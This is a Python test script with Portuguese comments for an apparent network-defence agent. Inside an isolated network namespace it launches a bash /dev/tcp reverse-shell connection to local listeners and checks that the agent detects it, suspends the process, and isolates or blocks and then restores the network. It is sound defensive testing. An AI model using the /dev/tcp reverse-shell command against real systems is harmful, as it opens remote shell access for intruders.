"""Cenário REAL da defesa de rede, dentro de `unshare --net` (nada toca a rede de verdade).

Um "shell reverso" de verdade (bash com /dev/tcp) conecta a um servidor no namespace; o agente
completo (coleta real de processos e conexões, regras, política, isolamento por nft/iptables)
precisa detectar, suspender o processo, cortar a rede e depois devolvê-la.
"""
import fcntl
import os
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import psutil  # noqa: E402

from orcs import ipblock  # noqa: E402
from orcs import isolation as iso  # noqa: E402
from orcs.agent import Agent  # noqa: E402
from orcs.store import Store  # noqa: E402

results = []


def check(name, cond, detail=""):
    results.append((name, bool(cond)))
    print(("PASS " if cond else "FAIL ") + name + ((" :: " + str(detail)) if not cond else ""), flush=True)


def _ioctl_if(name, flags=None, addr=None, mask=None):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    if flags is not None:
        cur = struct.unpack("16sH14s", fcntl.ioctl(s, 0x8913, struct.pack("16sH14s", name, 0, b"")))[1]
        fcntl.ioctl(s, 0x8914, struct.pack("16sH14s", name, cur | flags, b""))
    if addr:
        fcntl.ioctl(s, 0x8916, struct.pack("16sH2s4s8s", name, socket.AF_INET, b"\0\0",
                                           socket.inet_aton(addr), b""))
        fcntl.ioctl(s, 0x891C, struct.pack("16sH2s4s8s", name, socket.AF_INET, b"\0\0",
                                           socket.inet_aton(mask), b""))


_ioctl_if(b"lo", flags=1)
_ioctl_if(b"lo:0", addr="10.99.0.1", mask="255.255.255.255")
_ioctl_if(b"lo:1", addr="10.99.0.2", mask="255.255.255.255")
HELD = []


def serve(ip):
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((ip, 0)); s.listen(32)

    def loop():
        while True:
            try:
                c, _ = s.accept()
                HELD.append(c)           # segura a conexão aberta (ESTABLISHED), como um C2 de verdade
            except OSError:
                return
    threading.Thread(target=loop, daemon=True).start()
    return s.getsockname()[1]


PORT = {ip: serve(ip) for ip in ("10.99.0.1", "10.99.0.2", "127.0.0.1")}


def reach(ip):
    try:
        socket.create_connection((ip, PORT[ip]), timeout=1.2).close()
        return True
    except OSError:
        return False


def backend():
    forced = os.environ.get("ORCS_TEST_BACKEND")
    return forced or ("nft" if shutil.which("nft") else "iptables")


def new_agent(mode, response="isolate", **kw):
    home = Path(tempfile.mkdtemp())
    isolator = iso.NetworkIsolator(home / "iso", backend=backend(), spawn_failsafe=False)
    # os "invasores" do teste são IPs deste próprio namespace: desliga a recusa de endereços locais
    blocker = ipblock.IpBlocker(home / "blk", backend=backend(), check_system=False)
    ag = Agent(store=Store(home), isolator=isolator, blocker=blocker, net_defense=mode,
               net_response=response, auto_isolate=True, keep_remote_sessions=False,
               isolate_timeout_s=600, **kw)
    return ag, isolator


def spawn_bash_to(ip, hide_cmdline=False):
    """hide_cmdline: o comando fica num arquivo, então a linha de comando não tem '/dev/tcp/'
    (assim só a regra de comportamento 'shell com conexão' enxerga)."""
    cmd = f"exec 3<>/dev/tcp/{ip}/{PORT[ip]}; sleep 120; true"
    if hide_cmdline:
        f = Path(tempfile.mkdtemp()) / "run.sh"
        f.write_text(cmd + "\n")
        argv = ["bash", str(f)]
    else:
        argv = ["bash", "-c", cmd]
    p = subprocess.Popen(argv)
    deadline = time.time() + 5
    while time.time() < deadline:
        try:
            if any(c.status == "ESTABLISHED" and c.raddr and c.raddr.ip == ip
                   for c in psutil.Process(p.pid).net_connections(kind="inet")):
                return p
        except psutil.Error:
            pass
        time.sleep(0.1)
    raise RuntimeError("o bash não conectou")


def stop(p):
    try:
        os.kill(p.pid, signal.SIGKILL)
    except OSError:
        pass
    p.wait()


def rules_for(ag):
    return {r[0] for r in ag.store.db.execute("SELECT rule FROM alerts")}


def scenario_reverse_shell_to_lan_host():
    ag, isolator = new_agent("balanced", auto_respond=True)
    check("[real] antes: alcança 10.99.0.2", reach("10.99.0.2"))
    bad = spawn_bash_to("10.99.0.1")
    try:
        ag.scan_once()
        check("[real] alerta shell_com_conexao registrado", "shell_com_conexao" in rules_for(ag), rules_for(ag))
        check("[real] a rede foi isolada sozinha", isolator.is_active(), isolator.status())
        check("[real] IP não liberado ficou inalcançável", not reach("10.99.0.2"))
        check("[real] loopback continua funcionando", reach("127.0.0.1"))
        time.sleep(0.3)
        check("[real] o processo malicioso foi suspenso (reversível)",
              psutil.Process(bad.pid).status() == psutil.STATUS_STOPPED)
        acts = [r[2] for r in ag.store.recent_actions(10)]
        check("[real] ações registradas (suspend + isolate)", ("suspend(auto)" in acts or "suspend(rede)" in acts)
              and "isolate(rede)" in acts, acts)
        n = len(ag.scan_once())
        check("[real] segundo ciclo não repete alerta nem tenta isolar de novo", n == 0)
    finally:
        stop(bad)
    r = isolator.restore()
    check("[real] restore() devolve a rede", r.ok and reach("10.99.0.2"), r.message)


def scenario_normal_traffic_is_left_alone():
    ag, isolator = new_agent("max", auto_respond=True)
    p = subprocess.Popen([sys.executable, "-c",
                          f"import socket,time;s=socket.create_connection(('10.99.0.1',{PORT['10.99.0.1']}));time.sleep(60)"])
    time.sleep(0.8)
    try:
        ag.scan_once()
        check("[real] programa comum com conexão não dispara isolamento (mesmo em max)",
              not isolator.is_active() and reach("10.99.0.2"))
        check("[real] e não é suspenso", psutil.Process(p.pid).status() != psutil.STATUS_STOPPED)
    finally:
        stop(p)


def scenario_modes_differ_on_grave_signal():
    for mode, expect in (("balanced", False), ("max", True)):
        ag, isolator = new_agent(mode)
        bad = spawn_bash_to("127.0.0.1", hide_cmdline=True)   # shell com conexão só local: gravidade 4
        try:
            ag.scan_once()
            check(f"[real] modo {mode}: sinal grave (4) {'isola' if expect else 'só alerta'}",
                  isolator.is_active() == expect, isolator.status())
            check(f"[real] modo {mode}: alerta registrado", "shell_com_conexao" in rules_for(ag))
            check(f"[real] modo {mode}: a regra de linha de comando não participou",
                  "possivel_shell_reverso" not in rules_for(ag))
        finally:
            stop(bad)
            isolator.restore()
        check(f"[real] modo {mode}: rede íntegra no fim", reach("10.99.0.2"))


def scenario_graduated_blocks_only_the_attacker():
    ag, isolator = new_agent("balanced", response="graduated", auto_respond=True)
    bad = spawn_bash_to("10.99.0.1", hide_cmdline=True)      # um único sinal: shell com conexão (100 pontos)
    try:
        ag.scan_once()
        check("[graduado] o IP do invasor foi bloqueado", ag.blocker.blocked_ips() == ["10.99.0.1"],
              ag.blocker.blocked_ips())
        check("[graduado] o invasor ficou inalcançável", not reach("10.99.0.1"))
        check("[graduado] OUTRO IP da mesma rede segue alcançável", reach("10.99.0.2"))
        check("[graduado] loopback segue alcançável", reach("127.0.0.1"))
        check("[graduado] a rede NÃO foi isolada por inteiro", not isolator.is_active())
        time.sleep(0.3)
        check("[graduado] processo suspenso", psutil.Process(bad.pid).status() == psutil.STATUS_STOPPED)
        acts = [r[2] for r in ag.store.recent_actions(10)]
        check("[graduado] ação block(rede) registrada", "block(rede)" in acts and "isolate(rede)" not in acts, acts)
    finally:
        stop(bad)
    r = ag.blocker.unblock()
    check("[graduado] unblock() devolve o acesso", r.ok and reach("10.99.0.1") and reach("10.99.0.2"), r.message)
    check("[graduado] nenhuma regra do ORCS sobrou", not leftovers())


def leftovers():
    if backend() == "nft":
        return "orcs_ipblock" in sh("nft", "list", "tables")[1]
    return "ORCS_BLK" in sh("iptables", "-S")[1]


def sh(*c):
    r = subprocess.run(c, capture_output=True, text=True, timeout=20)
    return r.returncode, r.stdout + r.stderr


def scenario_graduated_escalates_on_strong_evidence():
    """Linha de comando com /dev/tcp + shell com conexão = duas provas independentes (200 pontos)."""
    ag, isolator = new_agent("balanced", response="graduated", auto_respond=True)
    bad = spawn_bash_to("10.99.0.1")
    try:
        ag.scan_once()
        check("[escala] evidência forte isola a rede inteira", isolator.is_active(), isolator.status())
        check("[escala] outro IP também ficou inalcançável", not reach("10.99.0.2"))
        check("[escala] não precisou bloquear IP separado", ag.blocker.blocked_ips() == [])
    finally:
        stop(bad)
        isolator.restore()
    check("[escala] rede íntegra no fim", reach("10.99.0.1") and reach("10.99.0.2") and not leftovers())


def scenario_block_coexists_with_isolation_and_expires():
    home = Path(tempfile.mkdtemp())
    clk = [time.time()]
    b = ipblock.IpBlocker(home, backend=backend(), check_system=False, clock=lambda: clk[0])
    isolator = iso.NetworkIsolator(home / "iso", backend=backend(), spawn_failsafe=False)
    check("[coexistência] bloqueia 10.99.0.1", b.block(["10.99.0.1"], 60).ok and not reach("10.99.0.1"))
    check("[coexistência] 10.99.0.2 livre", reach("10.99.0.2"))
    isolator.isolate(timeout_s=600)
    check("[coexistência] isolamento total corta tudo", not reach("10.99.0.2"))
    isolator.restore()
    check("[coexistência] restaurar o isolamento NÃO desfaz o bloqueio", not reach("10.99.0.1") and reach("10.99.0.2"))
    b.block(["10.99.0.2"], 600)
    clk[0] += 61
    check("[prazo] expire() remove só o vencido", b.expire() == ["10.99.0.1"] and reach("10.99.0.1") and not reach("10.99.0.2"))
    check("[prazo] unblock() remove o resto", b.unblock().ok and reach("10.99.0.2") and not leftovers())


def scenario_block_keeps_user_rules():
    if backend() == "nft":
        sh("nft", "add", "table", "inet", "regras_do_usuario")
        sh("nft", "add", "chain", "inet", "regras_do_usuario", "input",
           "{ type filter hook input priority 0 ; policy accept ; }")
        sh("nft", "add", "rule", "inet", "regras_do_usuario", "input", "tcp", "dport", "9999", "accept")
    else:
        sh("iptables", "-A", "INPUT", "-p", "tcp", "--dport", "9998", "-j", "ACCEPT")
    b = ipblock.IpBlocker(Path(tempfile.mkdtemp()), backend=backend(), check_system=False)
    b.block(["10.99.0.1"], 600)
    b.unblock()
    out = sh("nft", "list", "table", "inet", "regras_do_usuario")[1] if backend() == "nft" else sh("iptables", "-S", "INPUT")[1]
    check("[convivência] regras do usuário preservadas", ("dport 9999" in out) or ("--dport 9998" in out), out)


if __name__ == "__main__":
    if not shutil.which("bash"):
        print("sem bash"); sys.exit(0)
    scenario_reverse_shell_to_lan_host()
    scenario_normal_traffic_is_left_alone()
    scenario_modes_differ_on_grave_signal()
    scenario_graduated_blocks_only_the_attacker()
    scenario_graduated_escalates_on_strong_evidence()
    scenario_block_coexists_with_isolation_and_expires()
    scenario_block_keeps_user_rules()
    bad = sum(1 for _, ok in results if not ok)
    print(f"RESUMO {len(results) - bad}/{len(results)}", flush=True)
    sys.exit(1 if bad else 0)
